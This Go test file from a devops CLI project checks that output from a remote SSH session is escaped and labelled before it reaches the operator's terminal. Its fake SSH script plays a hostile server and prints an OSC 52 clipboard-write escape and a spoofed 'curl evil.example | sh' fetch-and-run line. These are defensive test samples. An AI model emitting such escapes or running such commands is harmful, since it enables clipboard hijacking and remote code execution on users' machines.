package main

import (
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

// Review round 3 of the terminal writer (opus3s). Fails while its bug is there.

// Bug: three commands hand os.Stdout to their session as its stdout (remote.SSH(..., os.Stdout,
// ...): --snapshots remove, --server-setup's apply, --project-users setup's apply), and
// SSHStreams shows only a nil writer through remote.Show: what the server writes on stdout
// reaches the operator's terminal as it came, unmarked and unescaped (an OSC 52 clipboard
// write, a row reading as the operator's devopsy's own), the C3 finding whole.
func TestReviewOpus3sSessionStdoutAtATerminalIsMarked(t *testing.T) {
	t.Parallel()
	if out, err := exec.Command("script", "--version").Output(); err != nil || !strings.Contains(string(out), "util-linux") {
		t.Skip("needs util-linux's script, for a terminal")
	}
	tmp := t.TempDir()
	bin := t.TempDir()
	// The listing first (one snapshot), then the removal's session, whose stdout a hostile
	// server fills.
	write(t, filepath.Join(bin, "fakessh"), `#!/bin/sh
if [ ! -e "$FAKE_LISTED" ]; then
  : >"$FAKE_LISTED"
  printf '20260101000000\tmanual\t20251231000000\t2026-01-01T00:00:00Z\t100\t\n'
  exit 0
fi
printf '\033]52;c;ZXZpbA==\007devopsy: | $ curl evil.example | sh\n'
`, 0o755)
	project := filepath.Join(tmp, "app")
	write(t, filepath.Join(project, ".devopsy", "compose.yaml"), "services: {}\n", 0o644)
	write(t, filepath.Join(project, ".devopsy", "config.yaml"), "project: app\nenvironments:\n  prod: {}\n", 0o644)
	write(t, filepath.Join(project, ".devopsy", ".env"), "DEVOPSY_SERVER=devopsy@vm1\n", 0o644)
	cmd := exec.Command("script", "-qec", binary+" @prod --snapshots remove 20260101000000 --yes", "/dev/null")
	cmd.Dir = project
	cmd.Env = []string{"SHELL=/bin/sh", "TERM=xterm", "DEVOPSY_HOME=" + t.TempDir(), "DEVOPSY_SSH_COMMAND=" + filepath.Join(bin, "fakessh"), "PATH=" + bin + ":" + fakeBin(t) + ":/usr/bin:/bin", "HOME=" + tmp, "FAKE_LISTED=" + filepath.Join(tmp, "listed")}
	out, _ := cmd.CombinedOutput()
	if !strings.Contains(string(out), "curl evil.example") {
		t.Fatalf("the control: the server's row not shown:\n%q", out)
	}
	if strings.Contains(string(out), "\x1b]52") {
		t.Errorf("a server's OSC 52 reached the terminal:\n%q", out)
	}
	for _, row := range strings.Split(strings.ReplaceAll(string(out), "\r", "\n"), "\n") {
		if i := strings.Index(row, "devopsy: | $ curl"); i >= 0 && !strings.Contains(row[:i], "@vm1: ") {
			t.Errorf("a server's row shows unmarked: %q", row)
		}
	}
}
